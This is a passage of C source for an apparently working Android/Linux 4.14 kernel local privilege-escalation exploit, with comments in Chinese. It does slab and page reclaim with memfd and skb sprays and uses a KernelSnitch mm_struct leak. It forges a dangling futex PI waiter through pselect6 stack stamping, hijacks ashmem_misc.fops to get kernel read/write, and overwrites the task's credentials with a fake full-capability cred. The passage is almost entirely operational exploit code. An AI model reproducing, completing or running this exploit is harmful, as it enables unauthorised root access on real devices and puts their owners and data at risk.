  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) kill_child(pre_ctx.childs[i]);
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) kill_child(post_ctx.childs[i]);
  for (size_t i = 0; i < spray_ctx.mm_cnt; i++) kill_child(spray_ctx.childs[i]);
  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    kill_child(prepare_ctx.childs[i]);
    prepare_ctx.childs[i] = -1;
  }
  waitpid(child_leak, NULL, 0);
  LOG("[*] children killed, memfds pinned: pre=%zu leak=1 post=%zu", pre_ctx.mm_cnt, post_ctx.mm_cnt);

  if (!kernelsnitch_found_collisions(ks)) {
    LOG("[-] KernelSnitch collision finding failed state=%d", ks->state);
    return 0;
  }
  LOG("[*] collisions found (%zu), bruteforcing...", ks->collisions);
  kernelsnitch_bruteforce(ks);
  uintptr_t leaked = (uintptr_t)ks->mm_struct;
  if (leaked == (uintptr_t)-1 || !leaked) {
    LOG("[-] KernelSnitch mm_struct leak failed");
    return 0;
  }
  page_base = leaked & ~(uintptr_t)(ORDER3_SIZE - 1);
  LOG("[+] leaked mm_struct=%016zx base=%016zx obj=%zu",
      (size_t)leaked, (size_t)page_base, (size_t)((leaked - page_base) / MM_SZ_414));

  build_payload(page_base);
  LOG("[*] payload_base=%016zx fake_lock=%016zx fake_w0=%016zx fake_task=%016zx fake_fops=%016zx target=%016zx",
      (size_t)payload_base, (size_t)fake_lock, (size_t)fake_w0, (size_t)fake_task,
      (size_t)fake_fops, (size_t)binwrite_target);

  /* ---- 准备回收 socket ---- */
  int sndbuf = 1 << 20;
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, reclaim_sv[p]) != 0) {
      LOG("[-] reclaim socketpair failed errno=%d", errno);
      return 0;
    }
    setsockopt(reclaim_sv[p][0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
    int fl = fcntl(reclaim_sv[p][1], F_GETFL, 0);
    if (fl >= 0) fcntl(reclaim_sv[p][1], F_SETFL, fl | O_NONBLOCK);
  }
  int pcp_shaping_sv[2];
  if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, pcp_shaping_sv) != 0) {
    LOG("[-] pcp shaping socketpair failed errno=%d", errno);
    return 0;
  }

  struct iovec iov;
  memset(&iov, 0, sizeof(iov));
  iov.iov_base = skb_buf;
  iov.iov_len = SKB_SEND_SIZE;
  struct msghdr msg;
  memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov;
  msg.msg_iovlen = 1;

  if (sendmsg(pcp_shaping_sv[0], &msg, 0) <= 0)
    LOG("[-] pcp shaping sendmsg failed errno=%d", errno);

  pin_to_core(0);
  sched_yield(); sched_yield(); sched_yield(); sched_yield();

  /* ---- 释放 leak slab 的其它对象 ---- */
  log_mm_slabinfo("A:before-any-close");
  for (size_t i = 0; i < pre_ctx.mm_cnt; i++) { close(pre_ctx.memfds[i]); pre_ctx.memfds[i] = -1; }
  log_mm_slabinfo("B:after-pre-close");
  for (size_t i = 0; i < post_ctx.mm_cnt; i++) { close(post_ctx.memfds[i]); post_ctx.memfds[i] = -1; }
  log_mm_slabinfo("C:after-post-close");
  for (size_t i = 0; i < spray_ctx.mm_cnt; i += mm_objs_per_slab) {
    close(spray_ctx.memfds[i]); spray_ctx.memfds[i] = -1;
  }
  close(pcp_shaping_sv[0]);
  close(pcp_shaping_sv[1]);
  log_mm_slabinfo("D:after-spray-close");

  /* ---- order-0 预填充 ---- */
  {
    size_t len = 16UL << 20;
    unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p != MAP_FAILED) {
      for (size_t off = 0; off < len; off += 4096) p[off] = 0;
      munmap(p, len);
    }
  }

  /* ---- 吸收 order-3 空闲页 ---- */
  order3_hold_begin(&msg);

  /* ---- 关 memfd_leak + drain → leak slab 页回 buddy ---- */
  close(memfd_leak);
  memfd_leak = -1;
  log_mm_slabinfo("E:after-leak-close");

  {
    int diag = 0;
    int di = 0;
    for (size_t i = 0; i < prepare_ctx.mm_cnt; i += mm_objs_per_slab) {
      if (prepare_ctx.memfds[i] >= 0) {
        close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1;
        if (diag) {
          char tag[32];
          snprintf(tag, sizeof(tag), "drain#%d", di);
          log_mm_slabinfo(tag);
        }
        di++;
      }
    }
  }
  log_mm_slabinfo("F:after-drain");

  /* ---- 立刻发 reclaim skb ---- */
  int reclaim_want = (int)env_long("STAGE34_RECLAIM_WANT", SKB_RECLAIM_PAIRS * 3);
  int skb_sent = 0;
  for (int i = 0; i < reclaim_want; i++) {
    int pair = i % SKB_RECLAIM_PAIRS;
    ssize_t sent = sendmsg(reclaim_sv[pair][0], &msg, MSG_DONTWAIT);
    if (sent <= 0) break;
    skb_sent++;
  }
  LOG("[*] reclaim sends=%d/%d (payload page %016zx)", skb_sent, reclaim_want, (size_t)page_base);

  log_mm_slabinfo("after-reclaim-sends");
  order3_hold_end();
  kernelsnitch_cleanup(ks);

  for (size_t i = 0; i < prepare_ctx.mm_cnt; i++) {
    if (prepare_ctx.memfds[i] >= 0) { close(prepare_ctx.memfds[i]); prepare_ctx.memfds[i] = -1; }
  }
  return skb_sent > 0;
}

/* ===================== pselect6 栈伪造（4.14） ===================== */
static uint64_t g_ps_in_t[PSELECT_WORDS], g_ps_out_t[PSELECT_WORDS], g_ps_ex_t[PSELECT_WORDS];
static uint64_t g_ps_in_c[PSELECT_WORDS], g_ps_out_c[PSELECT_WORDS], g_ps_ex_c[PSELECT_WORDS];

static void build_pselect_stamp(void) {
  memset(g_ps_in_t, 0, sizeof(g_ps_in_t));
  memset(g_ps_out_t, 0, sizeof(g_ps_out_t));
  memset(g_ps_ex_t, 0, sizeof(g_ps_ex_t));
  /* waiter+0x00 (tree.__rb_parent_color) = 写值；waiter+0x08 (rb_right) = 0 */
  g_ps_out_t[3] = (uint64_t)fake_fops;
  /* waiter+0x10 tree.rb_left = 写目标；+0x18..0x28 pi_tree=0；+0x30 task */
  g_ps_ex_t[0] = (uint64_t)binwrite_target;
  g_ps_ex_t[4] = (uint64_t)fake_task;
  /* in[0]、in[1] 用于“生成” res_in：waiter+0x38=lock, +0x40=prio|pad */
  g_ps_in_t[0] = (uint64_t)fake_lock;
  g_ps_in_t[1] = (uint64_t)STAMP_WAITER_PRIO;
}

/* 把 payload 位图里所有置 1 的 fd 号都 dup2 成 /dev/null（可读），
 * 这样 do_select 会把 in 位图原样变成 res_in → 写进 waiter+0x38..0x50。
 * 同时把还要用的 fd（log、回收 socket）挪到 ≥400 防止被 dup2 覆盖。 */
static int prepare_stamp_fds(void) {
  int need[PSELECT_NFDS];
  memset(need, 0, sizeof(need));
#define MARK_FDS(base, word)                                            \
  do {                                                                  \
    uint64_t _w = (uint64_t)(word);                                     \
    for (int _b = 0; _b < 64; _b++)                                     \
      if ((_w >> _b) & 1ULL) need[(base) + _b] = 1;                     \
  } while (0)
  MARK_FDS(0, g_ps_in_t[0]);
  MARK_FDS(64, g_ps_in_t[1]);
  MARK_FDS(192, fake_fops);
  MARK_FDS(0, binwrite_target);
  MARK_FDS(256, fake_task);
#undef MARK_FDS

  /* 先挪走 log fd */
  if (g_logfd >= 0 && g_logfd < 400) {
    int nfd = fcntl(g_logfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(g_logfd); g_logfd = nfd; }
  }
  /* 再挪走回收 socket（后面还要用） */
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    for (int i = 0; i < 2; i++) {
      int fd = reclaim_sv[p][i];
      if (fd >= 0 && fd < 400) {
        int nfd = fcntl(fd, F_DUPFD_CLOEXEC, 400);
        if (nfd >= 0) { close(fd); reclaim_sv[p][i] = nfd; }
      }
    }
  }

  int nullfd = open("/dev/null", O_RDONLY | O_CLOEXEC);
  if (nullfd < 0) { LOG("[-] open /dev/null errno=%d", errno); return 0; }
  if (nullfd < 400) {
    int nfd = fcntl(nullfd, F_DUPFD_CLOEXEC, 400);
    if (nfd >= 0) { close(nullfd); nullfd = nfd; }
  }
  int cnt = 0;
  for (int fd = 0; fd < PSELECT_NFDS; fd++) {
    if (!need[fd]) continue;
    if (dup2(nullfd, fd) != fd) {
      LOG("[-] dup2(nullfd=%d -> %d) failed errno=%d", nullfd, fd, errno);
      return 0;
    }
    cnt++;
  }
  LOG("[*] stamp fds ready: dup2 /dev/null onto %d fds (nullfd=%d)", cnt, nullfd);
  return 1;
}

/* ===================== futex PI 悬空 waiter + 触发 ===================== */
static uint32_t f_wait, f_pi_target, f_pi_chain, f_clean;
static _Atomic int g_waiter_tid, g_waiter_ready, g_waiter_waiting, g_owner_started;
static _Atomic int g_owner_release_req, g_owner_released;
static _Atomic int g_stamp_ready, g_scheduled, g_stamp_failed, g_clean_done;
static _Atomic int g_stop_stamp, g_stamp_done;
static _Atomic int g_clean_start, g_clean_ready, g_clean_entered;
static _Atomic int g_wrpi_ret, g_wrpi_errno, g_stamp_loops;
static _Atomic int g_ps_ret, g_ps_errno, g_ps_ok;
static _Atomic long long g_ps_in0, g_ps_in1;
static pthread_t g_clean_thread;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

static long futex_call(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                       uint32_t *uaddr2, uint32_t val3) {
  return syscall(SYS_futex, uaddr, op, val, timeout, uaddr2, val3);
}

static void *clean_holder(void *arg) {
  (void)arg;
  pin_to_core(4);
  while (!atomic_load(&g_clean_start)) usleep(500);
  futex_call(&f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&g_clean_ready, 1);
  while (!atomic_load(&g_clean_entered)) usleep(250);
  usleep(20000);
  futex_call(&f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

static void pi_cleanup_self(void) {
  atomic_store(&g_clean_start, 1);
  while (!atomic_load(&g_clean_ready)) usleep(1000);
  atomic_store(&g_clean_entered, 1);
  futex_call(&f_clean, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  futex_call(&f_clean, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pthread_join(g_clean_thread, NULL);
  LOG("[*] pi_cleanup_self done (dangling pi_blocked_on nulled)");
}

static long pselect_call(void) {
  memcpy(g_ps_in_c, g_ps_in_t, sizeof(g_ps_in_t));
  memcpy(g_ps_out_c, g_ps_out_t, sizeof(g_ps_out_t));
  memcpy(g_ps_ex_c, g_ps_ex_t, sizeof(g_ps_ex_t));
  return syscall(SYS_pselect6, PSELECT_NFDS, g_ps_in_c, g_ps_out_c, g_ps_ex_c, NULL, NULL);
}

static void *waiter_thread(void *arg) {
  (void)arg;
  pin_to_core(2);
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&g_waiter_tid, tid);

  if (pthread_create(&g_clean_thread, NULL, clean_holder, NULL) != 0) {
    LOG("[-] waiter: pthread_create(clean_holder) failed errno=%d", errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }

  long r = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) {
    LOG("[-] waiter: LOCK_PI(chain) ret=%ld errno=%d", r, errno);
    atomic_store(&g_stamp_failed, 1);
    return NULL;
  }
  atomic_store(&g_waiter_ready, 1);
  while (!atomic_load(&g_owner_started)) usleep(500);

  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  struct timespec timeout = {now.tv_sec + 20, now.tv_nsec};
  atomic_store(&g_waiter_waiting, 1);
  errno = 0;
  long wr = futex_call(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
  int we = errno;
  atomic_store(&g_wrpi_ret, (int)wr);
  atomic_store(&g_wrpi_errno, we);

  /* pselect6 栈伪造：一次让整个 waiter(0x50) 全被写好 */
  errno = 0;
  long pr = pselect_call();
  int pe = errno;
  atomic_store(&g_ps_ret, (int)pr);
  atomic_store(&g_ps_errno, pe);
  atomic_store(&g_ps_in0, (long long)g_ps_in_c[0]);
  atomic_store(&g_ps_in1, (long long)g_ps_in_c[1]);
  int ok = (pr >= 0) && (g_ps_in_c[0] == g_ps_in_t[0]) &&
           (g_ps_in_c[1] == g_ps_in_t[1]) && (g_ps_in_c[2] == 0) &&
           (g_ps_in_c[3] == 0) && (g_ps_in_c[4] == 0);
  atomic_store(&g_ps_ok, ok);
  atomic_store(&g_stamp_ready, 1);

  /* 两种模式：
   *  - 默认(loop)：一直 pselect 循环重写整段 waiter 栈（抗中断覆盖），
   *    风险：pselect 内部 zero_fd_set..do_select 重算 res_in 之间 waiter->lock=0。
   *  - STAGE34_SPIN_MODE=1：最后一次 pselect 后纯用户态自旋（无 syscall），
   *    但内核栈期间可能被中断帧覆盖。 */
  int loops = 0;
  if (getenv("STAGE34_SPIN_MODE")) {
    while (!atomic_load(&g_stop_stamp) && !atomic_load(&g_scheduled)) {
      pselect_call();
      loops++;
    }
    atomic_store(&g_stamp_loops, loops);
    if (!atomic_load(&g_scheduled)) {
      pselect_call();
      atomic_store(&g_stamp_done, 1);
      while (!atomic_load(&g_scheduled)) {
        __asm__ __volatile__("yield" ::: "memory");
      }
    }
  } else {
    while (!atomic_load(&g_scheduled)) {
      pselect_call();
      loops++;
    }
    atomic_store(&g_stamp_loops, loops);
  }

  futex_call(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  pi_cleanup_self();
  atomic_store(&g_clean_done, 1);
  for (;;) sleep(600);
  return NULL;
}

static void *owner_thread(void *arg) {
  (void)arg;
  pin_to_core(1);
  long r = futex_call(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (r != 0) {
    LOG("[-] owner: LOCK_PI(target) ret=%ld errno=%d", r, errno);
    return NULL;
  }
  while (!atomic_load(&g_waiter_ready)) usleep(500);
  atomic_store(&g_owner_started, 1);
  for (;;) {
    struct timespec ots;
    /* FUTEX_LOCK_PI 的 timeout 是 CLOCK_REALTIME 绝对时间 */
    clock_gettime(CLOCK_REALTIME, &ots);
    ots.tv_nsec += 300L * 1000 * 1000;
    if (ots.tv_nsec >= 1000000000L) { ots.tv_sec++; ots.tv_nsec -= 1000000000L; }
    errno = 0;
    long rr = futex_call(&f_pi_chain, FUTEX_LOCK_PI, 0, &ots, NULL, 0);
    if (rr == 0) break;
    if (atomic_load(&g_owner_release_req)) break;
  }
  long ur = futex_call(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  LOG("[*] owner: UNLOCK_PI(target) ret=%ld errno=%d", ur, errno);
  atomic_store(&g_owner_released, 1);
  for (;;) sleep(600);
  return NULL;
}

/* ===================== oracle：收包读回 payload 页 ===================== */
static int oracle_check(void) {
  int hit = 0;
  size_t cap = SKB_SEND_SIZE * 8;
  unsigned char *buf = malloc(cap);
  if (!buf) return 0;
  for (int p = 0; p < SKB_RECLAIM_PAIRS; p++) {
    size_t total = 0;
    for (;;) {
      if (total >= cap) break;
      ssize_t n = recv(reclaim_sv[p][1], buf + total, cap - total, MSG_DONTWAIT);
      if (n <= 0) break;
      total += (size_t)n;
    }
    if (total == 0) continue;
    size_t nmsg = total / SKB_SEND_SIZE;
    LOG("[*] oracle: pair %d recv %zu bytes (%zu msgs)", p, total, nmsg);
    for (size_t m = 0; m < nmsg; m++) {
      const unsigned char *mb = buf + m * SKB_SEND_SIZE;
      uint64_t v_scratch, v_r, v_l, v_w0r, v_w0pc, v_usage, v_lkowner, v_lk0;
      memcpy(&v_scratch, mb + SCRATCH_OFF, 8);
      memcpy(&v_r, mb + FOPS_OFF + 0x08, 8);
      memcpy(&v_l, mb + FOPS_OFF + 0x10, 8);
      memcpy(&v_w0r, mb + W0_OFF + 0x08, 8);
      memcpy(&v_w0pc, mb + W0_OFF + 0x00, 8);
      memcpy(&v_usage, mb + FAKE_TASK_OFF + TS_USAGE_OFF, 8);
      memcpy(&v_lkowner, mb + LOCK_OFF + RTM_OWNER, 8);
      memcpy(&v_lk0, mb + LOCK_OFF, 8);
      if (m == 0)
        LOG("[*] oracle: pair %d msg0 scratch=%016llx fops+8=%016llx fops+0x10=%016llx w0.right=%016llx usage=%016llx lkowner=%016llx lk0=%016llx",
            p, (unsigned long long)v_scratch, (unsigned long long)v_r, (unsigned long long)v_l,
            (unsigned long long)v_w0r, (unsigned long long)v_usage,
            (unsigned long long)v_lkowner, (unsigned long long)v_lk0);
      if (v_scratch == (uint64_t)fake_fops || v_r == (uint64_t)binwrite_target) {
        LOG("[+] ORACLE HIT pair=%d msg=%zu scratch=%016llx fops+8=%016llx fops+0x10=%016llx",
            p, m, (unsigned long long)v_scratch, (unsigned long long)v_r,
            (unsigned long long)v_l);
        hit = 1;
      }
    }
  }
  free(buf);
  return hit;
}

/* ===================== main ===================== */
int main(int argc, char **argv) {
  (void)argc; (void)argv;
  setvbuf(stdout, NULL, _IONBF, 0);
  setvbuf(stderr, NULL, _IONBF, 0);

  g_t0_ms = now_ms();
  g_logfd = open("/data/local/tmp/stage34.log", O_WRONLY | O_CREAT | O_TRUNC | O_APPEND | O_CLOEXEC, 0644);
  LOG("==== stage5 start ==== uid=%d pid=%d", getuid(), getpid());

  struct rlimit rl;
  if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
    rl.rlim_cur = rl.rlim_max;
    setrlimit(RLIMIT_NOFILE, &rl);
  }
  if (getrlimit(RLIMIT_NPROC, &rl) == 0) {
    rl.rlim_cur = rl.rlim_max;
    setrlimit(RLIMIT_NPROC, &rl);
  }

  skb_buf = malloc(SKB_SEND_SIZE);
  if (!skb_buf) { LOG("[-] malloc skb_buf failed"); return 1; }

  if (!leak_slide(&g_slide)) { LOG("[-] KASLR slide leak failed"); return 2; }
  g_text = SLIDE_LINK_BASE + g_slide;
  LOG("[+] KASLR slide=%llx image_text=%llx ashmem_misc.fops=%llx",
      (unsigned long long)g_slide, (unsigned long long)g_text, (unsigned long long)(g_text + OFF_ASHMEM_MISC_FOPS));
  if (!prepare_kernel_page()) {
    LOG("[-] prepare_kernel_page failed");
    return 2;
  }

  build_pselect_stamp();
  if (getenv("STAGE34_LOCK_PROBE")) {
    g_ps_in_t[0] = 0x1000ULL;   /* 故意非法：链一旦进入必崩 */
    LOG("[!] LOCK_PROBE: waiter->lock forced to 0x1000");
  }
  if (!prepare_stamp_fds()) {
    LOG("[-] prepare_stamp_fds failed");
    return 3;
  }

  f_wait = 0; f_pi_target = 0; f_pi_chain = 0; f_clean = 0;

  pthread_t owner_t, waiter_t;
  if (pthread_create(&owner_t, NULL, owner_thread, NULL) != 0 ||
      pthread_create(&waiter_t, NULL, waiter_thread, NULL) != 0) {
    LOG("[-] pthread_create failed errno=%d", errno);
    return 4;
  }

  for (int i = 0; i < 5000 && (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)); i++)
    usleep(1000);
  if (!atomic_load(&g_waiter_waiting) || !atomic_load(&g_owner_started)) {
    LOG("[-] waiter/owner did not arm (waiting=%d started=%d)",
        atomic_load(&g_waiter_waiting), atomic_load(&g_owner_started));
    return 5;
  }
  usleep(200000);
  LOG("[*] pre-requeue: wait=%08x target=%08x chain=%08x", f_wait, f_pi_target, f_pi_chain);

  errno = 0;
  long r1 = syscall(SYS_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)(uintptr_t)1, &f_pi_target, 0);
  LOG("[*] first CMP_REQUEUE_PI ret=%ld errno=%d (期望 -1/35 EDEADLK)", r1, errno);

  atomic_store(&g_owner_release_req, 1);
  for (int i = 0; i < 4000 && !atomic_load(&g_owner_released); i++) usleep(1000);
  LOG("[*] owner_released=%d", atomic_load(&g_owner_released));
  usleep(50000);

  uint32_t cmp = *(volatile uint32_t *)&f_wait;
  errno = 0;
  long r2 = syscall(SYS_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)(uintptr_t)1, &f_pi_target, cmp);
  LOG("[*] second CMP_REQUEUE_PI cmp=%u ret=%ld errno=%d (期望 1)", cmp, r2, errno);

  for (int i = 0; i < 3000 && !atomic_load(&g_stamp_ready) && !atomic_load(&g_stamp_failed); i++)
    usleep(1000);
  LOG("[*] WRPI ret=%d errno=%d stamp_ready=%d failed=%d waiter_tid=%d",
      atomic_load(&g_wrpi_ret), atomic_load(&g_wrpi_errno), atomic_load(&g_stamp_ready),
      atomic_load(&g_stamp_failed), atomic_load(&g_waiter_tid));
  LOG("[*] pselect ret=%d errno=%d res_in=[%016llx %016llx ...] expect=[%016llx %016llx] ok=%d",
      atomic_load(&g_ps_ret), atomic_load(&g_ps_errno),
      (unsigned long long)atomic_load(&g_ps_in0), (unsigned long long)atomic_load(&g_ps_in1),
      (unsigned long long)g_ps_in_t[0], (unsigned long long)g_ps_in_t[1], atomic_load(&g_ps_ok));

  {
    struct local_sched_attr ga;
    memset(&ga, 0, sizeof(ga));
    errno = 0;
    long gr = syscall(SYS_sched_getattr, atomic_load(&g_waiter_tid), &ga, sizeof(ga), 0);
    LOG("[*] getattr(before): ret=%ld errno=%d policy=%u nice=%d prio=%u",
        gr, errno, ga.sched_policy, ga.sched_nice, ga.sched_priority);
  }

  int no_trigger = getenv("STAGE34_NO_TRIGGER") != NULL;
  if (atomic_load(&g_stamp_ready) && atomic_load(&g_ps_ok) && !no_trigger) {
    if (getenv("STAGE34_SPIN_MODE")) {
      atomic_store(&g_stop_stamp, 1);
      while (!atomic_load(&g_stamp_done)) {
        __asm__ __volatile__("yield" ::: "memory");
      }
    } else {
      usleep(300);   /* 让 pselect loop 处于稳态再触发 */
    }
    struct local_sched_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.size = sizeof(attr);
    attr.sched_policy = 0;
    attr.sched_nice = 1;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, atomic_load(&g_waiter_tid), &attr, 0);
    LOG("[*] sched_setattr(nice 0->1) ret=%ld errno=%d", sr, errno);
    {
      struct local_sched_attr ga;
      memset(&ga, 0, sizeof(ga));
      errno = 0;
      long gr = syscall(SYS_sched_getattr, atomic_load(&g_waiter_tid), &ga, sizeof(ga), 0);
      LOG("[*] getattr(after): ret=%ld errno=%d policy=%u nice=%d",
          gr, errno, ga.sched_policy, ga.sched_nice);
    }
  } else {
    LOG("[*] skip trigger (stamp_ready=%d ps_ok=%d no_trigger=%d)",
        atomic_load(&g_stamp_ready), atomic_load(&g_ps_ok), no_trigger);
  }
  atomic_store(&g_scheduled, 1);

  for (int i = 0; i < 3000 && !atomic_load(&g_clean_done); i++) usleep(1000);
  LOG("[*] stamp loops=%d clean_done=%d", atomic_load(&g_stamp_loops), atomic_load(&g_clean_done));

  /* ---------- 阶段 5 判定：ashmem_misc.fops 劫持 + configfs kRead/kWrite ---------- */
  int pass = 0;
  int hfd = -1;
  int hijacked = 0, safe_exit = 0;
  {
    hfd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    LOG("[*] hijack: open(/dev/ashmem) fd=%d errno=%d", hfd, errno);
    if (hfd >= 0) {
      char lbuf[64];
      memset(lbuf, 0, sizeof(lbuf));
      errno = 0;
      ssize_t kr = noh_kread(hfd, (uintptr_t)(g_text + OFF_LINUX_BANNER), lbuf, 40);
      LOG("[*] kread(linux_banner) ret=%zd errno=%d str='%.32s'", kr, errno, lbuf);
      int banner_ok = (kr == 40 && strncmp(lbuf, "Linux version 4.14.116", 22) == 0);
      uint64_t cur = 0;
      errno = 0;
      ssize_t r1 = noh_kread(hfd, binwrite_target, &cur, 8);
      hijacked = (r1 == 8 && cur == (uint64_t)fake_fops);
      LOG("[*] kread(ashmem_misc.fops slot) ret=%zd errno=%d value=%016llx expect=%016zx -> %s",
          r1, errno, (unsigned long long)cur, (size_t)fake_fops, hijacked ? "HIJACKED" : "MISMATCH");
      /* 尝试用 kwrite 还原全局 fops（未劫持时 pwrite 走真 ashmem fops → EINVAL，无害） */
      uint64_t real_fops = g_text + OFF_ASHMEM_FOPS;
      errno = 0;
      ssize_t w1 = noh_kwrite(hfd, binwrite_target, &real_fops, 8);
      int werr = errno;
      uint64_t back = 0;
      errno = 0;
      ssize_t r2 = noh_kread(hfd, binwrite_target, &back, 8);
      int restored = (r2 == 8 && back == real_fops);
      LOG("[*] restore ashmem_misc.fops: kwrite=%zd errno=%d kread=%zd value=%016llx %s",
          w1, werr, r2, (unsigned long long)back, restored ? "RESTORED" : "NOT_CONFIRMED");
      if (hijacked) {
        uint32_t pep = 0, pep3 = 0;
        errno = 0;
        ssize_t p1 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        int e1 = errno;
        errno = 0;
        ssize_t p2 = noh_kwrite(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        int e2 = errno;
        errno = 0;
        ssize_t p3 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep3, 4);
        int e3 = errno;
        LOG("[*] kwrite self-test perf_event_paranoid: read=%zd/%u(e%d) write=%zd(e%d) readback=%zd/%u(e%d)",
            p1, pep, e1, p2, e2, p3, pep3, e3);
        uint64_t ic[20];
        memset(ic, 0, sizeof(ic));
        ssize_t q1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic));
        LOG("[*] init_cred kread=%zd usage=%llu uid=%llu cap_permitted=%016llx security=%016llx user_ns=%016llx",
            q1, (unsigned long long)(ic[0] & 0xffffffffULL), (unsigned long long)((ic[0] >> 32) & 0xffffffffULL),
            (unsigned long long)ic[6], (unsigned long long)ic[15], (unsigned long long)ic[17]);
        /* ---------- 阶段 6（退出码探针版）：fake cred + setresgid/setresuid 注册 HKIP root ---------- */
        int uid0 = 0;
        {
          int rc = 0;
          pin_to_core(0);
          uint64_t off0 = 0;
          ssize_t o1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          (void)o1; (void)o3;
          if (!(o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000)) return 27;
          uint64_t ic[20];
          memset(ic, 0, sizeof(ic));
          if (noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic)) != 160) return 28;
          unsigned char fc[160];
          memcpy(fc, ic, 160);
          uint64_t full_caps = ic[6];
          {
            uint32_t usage = 0x100;
            memcpy(fc, &usage, 4);
            for (int i = 0; i < 8; i++) { uint32_t v = 2000; memcpy(fc + 4 + i * 4, &v, 4); }
            uint64_t z = 0;
            memcpy(fc + 0x28, &z, 8);
            memcpy(fc + 0x30, &z, 8);
            memcpy(fc + 0x38, &full_caps, 8);
            memcpy(fc + 0x40, &full_caps, 8);
            memcpy(fc + 0x48, &z, 8);
          }
          uintptr_t fake_cred = payload_base + 0x4000;
          if (noh_kwrite(hfd, fake_cred, fc, 160) != 160) return 29;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_REAL_CRED), &fake_cred, 8) != 8) return 30;
          if (noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &fake_cred, 8) != 8) return 31;
          g_milestone = 32;
          int cf = open("/proc/self/attr/current", O_RDONLY|O_CLOEXEC);
          int cerr = errno;
          if (cf < 0) return 50 + (cerr > 30 ? 30 : cerr);
          char ctx[80];
          memset(ctx, 0, sizeof(ctx));
          ssize_t cn = read(cf, ctx, 79);
          int crerr = errno;
          close(cf);
          if (cn <= 0) return 90 + (crerr > 15 ? 15 : crerr);
          if (strncmp(ctx, "u:r:kernel", 10) == 0) return 200;
          if (strncmp(ctx, "u:r:shell", 9) == 0) return 201;
          if (strncmp(ctx, "u:r:init", 8) == 0) return 202;
          if (strncmp(ctx, "u:r:su", 6) == 0) return 203;
          if (strncmp(ctx, "u:r:untrusted", 13) == 0) return 204;
          return 210 + (int)(unsigned char)ctx[2];   /* e.g. 'r' if u:r:xxx */
        }
        pass = (banner_ok && p2 == 4 && p3 == 4 && pep3 == pep);
        if (uid0) LOG("[+] stage6: UID=0 achieved via init_cred");
      }
      /* 安全退出的判据：已确认还原；或 pread 走的是真 ashmem（r1==0）说明根本没被劫持 */
      safe_exit = restored || (r1 == 0);
      /* 注意：hfd 保持打开，绝不 lseek/close */
    } else {
      /* 打不开 /dev/ashmem：无法确认是否劫持成功；若之前刚写了 fops 则不能退出 */
      safe_exit = 1;
    }
  }
  LOG("[%s] stage5 %s", pass ? "+" : "-",
      pass ? "HIT: fops hijack + configfs kRead/kWrite OK" : "FAIL");
  LOG("==== stage5 end ====");
  if (g_logfd >= 0) close(g_logfd);
  if (!safe_exit) {
    LOG("[!] hijack state unconfirmed; keeping process alive to hold payload page");
    for (;;) sleep(600);
  }
  if (g_milestone >= 11) return g_milestone;
  return pass ? 0 : 10;
}
